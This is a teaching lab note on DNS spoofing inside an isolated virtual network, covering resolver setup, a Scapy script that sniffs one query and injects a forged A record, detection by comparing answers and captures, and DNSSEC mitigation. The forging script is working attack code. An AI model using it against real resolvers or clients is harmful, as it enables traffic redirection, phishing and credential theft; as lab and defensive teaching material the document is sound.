---
title: DNS Spoofing Lab
aliases:
  - DNS Forgery Lab
  - DNS Cache Poisoning Exercise
tags:
  - network-security
  - network-attacks
  - dns
  - lab
type: lab
status: reviewed
created: 2026-11-23
updated: 2026-11-23
---

# DNS Spoofing Lab

> [!info]+ Key idea
>
> DNS spoofing means injecting a false DNS answer so a name resolves to an address chosen by the attacker. In this lab you run a lab resolver on `192.168.56.0/24`, inject one forged answer for a fictional name, observe the client accept it, then detect the forgery by comparing answers and mitigate it with DNSSEC validation and encrypted DNS.

## Title

DNS spoofing against a controlled lab resolver: forging a single A record, detecting the mismatch, and preventing it with DNSSEC and validation.

## Objective

By the end of this lab you will be able to:

1. Describe the DNS query/response message format and the role of the transaction ID and TTL.
2. Operate a lab-only resolver with `dnsmasq` and query it with `dig` or `nslookup`.
3. Inject one forged DNS response with Scapy and observe the client's cached answer change.
4. Detect the forgery by comparing answers from two resolvers and by inspecting the capture.
5. Mitigate the attack with DNSSEC validation on a local validating resolver and explain why encryption (DoT/DoH) helps only against a subset of threats.

The theory behind this exercise is in [[DNS-Spoofing]], [[DNS-Cache-Poisoning]], and [[DNS]].

## Difficulty

Intermediate. You should be comfortable with the command line, basic Python, and reading a packet capture. DNSSEC adds a short configuration step but no cryptography mathematics.

## Learning Outcomes

After this lab you can explain why UDP-based DNS with no authentication is forgeable, identify the exact DNS fields an attacker must guess, distinguish a client-side cache poisoning from a resolver cache poisoning, write a detection check that compares two answers, and configure a validating resolver. You will also understand why source-port randomisation raised the bar but did not eliminate the underlying trust problem.

## Prerequisites

- [[DNS]] and [[UDP]] from `01-Networking-Fundamentals/`, including the idea of recursive resolution and resource records (RRs).
- Basic IP networking: `192.168.56.0/24`, UDP port 53, and how a stub client chooses a resolver.
- Python 3 basics and the ability to run a virtual environment, as in [[ARP-Spoofing-Lab]].
- Familiarity with `dig` output (ANSWER SECTION, TTL, status).

## Required Tools

- Two or three Ubuntu 24.04 LTS VMs on a host-only network: `resolver-vm` (`192.168.56.53`), `client-vm` (`192.168.56.20`), and `attack-vm` (`192.168.56.10`).
- `dnsmasq` on the resolver, `dnsutils` (`dig`) on the client, Python 3.11+ with `scapy` on the attacker.
- Wireshark or TShark and `tcpdump` for capture and analysis.
- Optional for the mitigation: `unbound` with DNSSEC validation enabled.
- Dummy credentials `labuser` / `Lab-Only-Password-123` on every VM.

## Lab Environment

> [!warning]+ Isolation is mandatory
>
> Use only a host-only or internal virtual network. Take a snapshot of each VM before starting (`dns-lab-clean`). Configure the lab resolver with a fictional name such as `lab.example.test`; never query or poison a real public resolver, never target a public IP, and never capture traffic from a third party. The fictional top-level domain `.test` is reserved by IETF for testing (RFC 6761), so no real service is affected. Use only the dummy credentials `labuser` / `Lab-Only-Password-123`.

The resolver is authoritative for `lab.example.test` and answers from a simple hosts file. The client uses the resolver's IP in `/etc/resolv.conf`. The attacker is on the same Layer 2 segment so it can observe queries and inject a reply before the real one arrives.

## Network Topology

```mermaid
sequenceDiagram
    participant C as Client 192.168.56.20
    participant R as Lab resolver 192.168.56.53
    participant A as Attacker 192.168.56.10
    C->>R: Query lab.example.test A, ID=0x1234
    A->>C: Forged reply, ID=0x1234, answer=192.168.56.10
    R->>C: Real reply, ID=0x1234, answer=192.168.56.80
    Note over C: First accepted answer may be cached
```

The race is the point: the attacker hears the query (because of the shared broadcast domain) and replies before the resolver. A correct forged reply must match the 16-bit transaction ID and the question section, which is why source-port and ID randomisation matter.

## IP Addressing Plan

| Role | Hostname | IP address | Function | Notes |
|---|---|---|---|---|
| Client | `client-vm` | `192.168.56.20` | Sends DNS queries | Stub resolver points to `.53` |
| Lab resolver | `resolver-vm` | `192.168.56.53` | Authoritative/forwarding resolver | `dnsmasq` or `unbound` |
| Attacker | `attack-vm` | `192.168.56.10` | Injects one forged reply | Scapy, same broadcast domain |
| Legit web host | `web-vm` | `192.168.56.80` | True A record target | Dummy Apache/nginx page |
| Forged target | — | `192.168.56.10` | Attacker's own address | False answer value |

All addresses are inside `192.168.56.0/24`; nothing in this lab leaves the virtual network.

## Safety Requirements

- Keep the resolver, client, attacker, and web VM on the same host-only adapter with no NAT or bridged path to a production network.
- Snapshot all VMs before starting and restore them afterwards.
- Use only fictional names under `.test` and only RFC 1918 addresses in `192.168.56.0/24`.
- Inject exactly one forged reply per exercise. Do not run a looping responder and do not poison a cache used outside the lab.
- Do not collect or forward real credentials, and do not browse the internet through the lab resolver.
- Never apply these techniques to a real DNS server or third-party network.

## Initial Configuration

On `resolver-vm`, install and configure a minimal authoritative resolver:

```bash
# Purpose: install dnsmasq and define the fictional lab name.
sudo apt update
sudo apt install -y dnsmasq dnsutils
echo "address=/lab.example.test/192.168.56.80" | sudo tee /etc/dnsmasq.d/lab.conf
sudo systemctl restart dnsmasq
sudo ss -lunp | grep ':53'
```

Purpose: `apt install` adds `dnsmasq` (a lightweight DNS forwarder) and `dig`. The `address=` line in `/etc/dnsmasq.d/lab.conf` tells dnsmasq to answer any query for `lab.example.test` with `192.168.56.80`. `systemctl restart` applies it, and `ss -lunp` confirms UDP port 53 is listening (requires root to see the process name). Expected error if another service owns port 53: `dnsmasq: failed to create listening socket for port 53: Address already in use` — stop `systemd-resolved` on that interface or use a different lab port.

On `client-vm`, point DNS at the lab resolver:

```bash
# Purpose: make the client query only the lab resolver for the test.
echo "nameserver 192.168.56.53" | sudo tee /etc/resolv.conf
dig @192.168.56.53 lab.example.test A +short
```

Expected output is `192.168.56.80`. The `@` flag selects the server explicitly, `A` requests IPv4 address records, and `+short` prints only the answer. If you get `connection timed out`, check that dnsmasq is listening on the correct interface and that no host firewall blocks UDP 53.

On `attack-vm`, prepare Scapy as in the ARP lab (`python3 -m venv`, `pip install scapy`). Confirm you can see client queries with `sudo tcpdump -i enp0s8 udp port 53 -n`.

## Step-by-Step Procedure

1. From `client-vm`, flush any DNS cache: `sudo systemctl restart systemd-resolved` or `sudo resolvectl flush-caches` (command depends on version).
2. Start a capture on `attack-vm`: `sudo tcpdump -i enp0s8 -w ~/dns-lab.pcap udp port 53`.
3. From `client-vm`, run `dig lab.example.test A`. Observe the answer `192.168.56.80` and note the transaction ID in Wireshark.
4. On `attack-vm`, run the single-packet forgery script (see Scripts). It reads the captured query ID and sends one forged reply claiming `lab.example.test` is `192.168.56.10`.
5. From `client-vm`, run `dig @192.168.56.53 lab.example.test A` again. If the client cache accepted the forged answer, the result is the attacker address. `dig` with `@` bypasses the local cache, so also test with plain `dig` to see cached behaviour.
6. Detection exercise A: compare answers from two independent resolvers (the lab resolver and `8.8.8.8` is forbidden — instead use a second lab resolver VM or query the authoritative dnsmasq directly with `dig @192.168.56.53`). A mismatch indicates poisoning.
7. Detection exercise B: in Wireshark, filter `dns` and inspect whether two replies arrived for one query, whether their TTLs differ, and whether the answer IP is unexpected.
8. Mitigation exercise: configure an `unbound` validating resolver on `resolver-vm`, enable DNSSEC with `auto-trust-anchor-file`, and confirm `dig @192.168.56.53 lab.example.test A +dnssec` returns the `ad` (authenticated data) flag for signed zones. Explain why `.test` is unsigned and therefore cannot demonstrate a positive validation result — use the lab only to show that an unsigned forged answer would fail validation in a signed environment.
9. Repeat step 5 with validation enabled and document that forged answers for signed zones would be rejected.

## Commands

| Command | Purpose | Syntax and key flags | Privileges | Expected output / errors |
|---|---|---|---|---|
| `dig @SERVER NAME TYPE +short` | Query a DNS server directly | `@` sets server, `TYPE` is `A`/`TXT`, `+short` trims output | None | `192.168.56.80`; `;; communications error to ... timed out` if the resolver is down |
| `dig NAME +dnssec` | Request DNSSEC records | `+dnssec` sets the DO bit and shows RRSIG | None | `ad` flag in header for validated data; `se` for secure |
| `ss -lunp` | List listening UDP sockets | `-l` listening, `-u` UDP, `-n` numeric, `-p` process | Root for process names | `udp UNCONN 0 0 0.0.0.0:53 ... users:(("dnsmasq",...))` |
| `systemctl restart dnsmasq` | Apply resolver config | Standard systemd verb | `sudo` | No output on success; `Job for dnsmasq.service failed` if config is invalid |
| `resolvectl flush-caches` | Clear the system DNS cache | Standard subcommand | `sudo` | No output; confirms a clean test starting point |
| `tcpdump -i IFACE udp port 53 -w FILE` | Capture DNS traffic | `udp port 53` capture filter, `-w` writes PCAP | `sudo` | Packet count on exit |
| Scapy `send()` / `sr()` | Send or send-and-receive packets | `send()` no reply expected; `sr()` waits | Root/raw socket | `Sent 1 packets.` |

Every command is verified by re-running `dig` and comparing the returned address, or by reading the PCAP in TShark with `tshark -r dns-lab.pcap -Y "dns"`.

## Scripts

Save as `~/dns_forge_once.py` on the attacker. It listens briefly for one query and answers it once.

```python
#!/usr/bin/env python3
# Authorized lab use only: one forged DNS answer.
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, sniff, send

CLIENT_IP = "192.168.56.20"
RESOLVER_IP = "192.168.56.53"
FORGED_IP = "192.168.56.10"
NAME = "lab.example.test"

def forge(pkt):
    if not (pkt.haslayer(DNS) and pkt.haslayer(DNSQR)):
        return
    qname = pkt[DNSQR].qname.decode().rstrip(".")
    if qname != NAME:
        return
    txid = pkt[DNS].id                 # must match the query ID
    answer = DNSRR(rrname=NAME, type="A", ttl=300, rdata=FORGED_IP)
    reply = (IP(src=RESOLVER_IP, dst=CLIENT_IP) /
             UDP(sport=53, dport=pkt[UDP].sport) /
             DNS(id=txid, qr=1, aa=1, qd=pkt[DNS].qd, an=answer))
    send(reply, count=1)
    print(f"Forged one answer for {NAME} -> {FORGED_IP}, ID={hex(txid)}")

# Capture only the first matching query, then stop.
sniff(filter=f"udp port 53 and host {CLIENT_IP}", prn=forge, count=1, timeout=15)
```

Explanation: `DNS(id=txid, qr=1, aa=1, ...)` sets the response bit (`qr=1`) and authoritative answer bit (`aa=1`). Reusing `pkt[DNS].qd` copies the original question exactly, and matching `pkt[DNS].id` satisfies the transaction-ID check. `UDP(sport=53)` makes the reply appear to come from the resolver. `count=1` and `sniff(count=1)` ensure a single demonstration packet. Expected output is one printed line; if nothing prints, no query was seen — check the capture filter and interface.

## Expected Output

Before the attack, `dig @192.168.56.53 lab.example.test A +short` prints:

```text
192.168.56.80
```

After the forged answer is accepted, a plain `dig lab.example.test A +short` may print (illustrative output, BIND 9 `dig`):

```text
192.168.56.10
```

The two addresses differ only in the last octet, which is why detection must look at the answer value and TTL rather than at whether an answer exists. In Wireshark, a single query with two replies is the clearest indicator.

## Packet-Level Explanation

DNS messages are defined by RFC 1035. A standard query/response has a 12-byte header followed by question and answer sections.

| DNS field | Size | Legitimate resolver reply | Forged reply |
|---|---|---|---|
| Transaction ID | 2 bytes | Matches query, e.g. `0x1234` | Must match query exactly |
| Flags | 2 bytes | `QR=1, AA=1, RD=1, RA=1` | Same bits copied to look valid |
| QDCOUNT | 2 bytes | `1` | `1` (copied question) |
| ANCOUNT | 2 bytes | `1` | `1` |
| NSCOUNT / ARCOUNT | 2 bytes each | `0` / `0` | `0` / `0` |
| QNAME | variable | `lab.example.test` | copied from query |
| QTYPE / QCLASS | 2 bytes each | `A` / `IN` | `A` / `IN` |
| Answer NAME | variable | `lab.example.test` | same name |
| Answer TYPE / CLASS | 2 bytes each | `A` / `IN` | `A` / `IN` |
| TTL | 4 bytes | e.g. `300` | attacker-chosen, often longer |
| RDLENGTH | 2 bytes | `4` for IPv4 | `4` |
| RDATA | 4 bytes | `192.168.56.80` | `192.168.56.10` |

Normal behaviour is a single reply from the configured resolver with a matching ID and a plausible TTL. Abnormal behaviour is a second reply, an unexpected RDATA value, or a TTL inconsistent with the zone's normal policy. The attack works because classic DNS has no cryptographic authentication of answers: matching the ID and question is enough for many stub resolvers. Source-port randomisation (RFC 5452) makes blind off-path forgery harder, but an on-path attacker in this lab simply reads the query, so randomisation does not help. DNSSEC (RFC 4033-4035) changes the trust model by signing records, so a forged answer without a valid RRSIG is rejected by a validating resolver.

## Security Analysis

The root cause is unauthenticated UDP responses: the protocol trusts any reply whose ID and question match. Prerequisites are on-path visibility (or, historically, the ability to guess the ID and port). The impact includes phishing, credential theft through fake sites, and traffic redirection. A stub client is the easiest target because it typically caches little; a recursive resolver is a higher-value target because poisoning it affects many users.

Detection combines answer comparison across resolvers, monitoring for duplicate replies per query, and alerting on unusual TTLs or answer addresses. DNSSEC is the protocol-level mitigation for answer authenticity and is most effective when the zone is signed and the stub or local resolver validates. Transport encryption (DNS over TLS, RFC 7858, or DNS over HTTPS, RFC 8484) protects queries and answers from an on-path observer but does not authenticate the data itself; it also moves trust to the encrypted resolver. Operationally, the strongest posture is a validating local resolver plus encrypted transport to it, with monitoring for validation failures.

## Verification

- `dig @192.168.56.53 lab.example.test A +short` returns `192.168.56.80` before the attack.
- After the script, the client's cache or answer returns `192.168.56.10` at least once.
- TShark shows two DNS replies for one query: `tshark -r dns-lab.pcap -Y "dns.flags.response==1" -T fields -e dns.id -e dns.a`.
- With an `unbound` validating resolver and a signed test zone, a forged answer is rejected and `dig +dnssec` shows `ad` for the legitimate signed answer.
- No query or forged packet ever leaves `192.168.56.0/24` (verify with a capture on the host-only interface only).

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `dig` times out | dnsmasq not listening or firewall | Check `ss -lunp` and `sudo ufw allow from 192.168.56.0/24 to any port 53 proto udp` |
| Forged answer ignored | Transaction ID or question mismatch | Copy `pkt[DNS].qd` and `pkt[DNS].id` exactly as in the script |
| Two answers but cache unchanged | Client uses encrypted DNS or its own stub cache | Point `/etc/resolv.conf` at the lab resolver and flush caches |
| `dnsmasq` port 53 conflict | `systemd-resolved` owns the port | Stop it on the lab interface or bind dnsmasq to the lab IP with `listen-address=` |
| DNSSEC shows no `ad` flag | Test zone is unsigned | Expected for `.test`; validation only proves authenticity for signed zones |

## Cleanup

1. On the client, restore `/etc/resolv.conf` to its original contents and flush caches.
2. On the resolver, remove `/etc/dnsmasq.d/lab.conf` and any `unbound` test configuration, then restart the services.
3. Delete `~/dns_forge_once.py` and `~/dns-lab.pcap` if not needed for a report.
4. Power off all VMs and restore the `dns-lab-clean` snapshot. Confirm `dig @192.168.56.53 lab.example.test A +short` no longer resolves, or resolves only as you intentionally configured.
5. Remove the virtual environment used for Scapy if this was the last Scapy lab.

## Questions

1. Why must the forged reply copy the transaction ID and the full question section?
2. Why does an on-path attacker defeat source-port randomisation?
3. What does the `ad` flag mean, and why is it absent for a `test` zone?
4. How does DNSSEC differ from DNS over TLS in what it protects?
5. Why is poisoning a recursive resolver more damaging than poisoning a single client?

## References

- [RFC 1035: Domain Names — Implementation and Specification](https://www.rfc-editor.org/rfc/rfc1035) — IETF, 1987. Accessed 2026-11-23.
- [RFC 4033: DNS Security Introduction and Requirements](https://www.rfc-editor.org/rfc/rfc4033) — IETF, 2005. Accessed 2026-11-23.
- [RFC 5452: Measures for Making DNS More Resilient against Forged Answers](https://www.rfc-editor.org/rfc/rfc5452) — IETF, 2009. Accessed 2026-11-23.
- [RFC 6761: Special-Use Domain Names](https://www.rfc-editor.org/rfc/rfc6761) — IETF, 2013. Accessed 2026-11-23.
- [dnsmasq man page](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html) — Simon Kelley / dnsmasq project, current. Accessed 2026-11-23.
- [Unbound documentation](https://docs.nlnetlabs.nl/unbound/) — NLnet Labs, current. Accessed 2026-11-23.
- [Scapy documentation](https://scapy.readthedocs.io/en/latest/) — Scapy project, current. Accessed 2026-11-23.
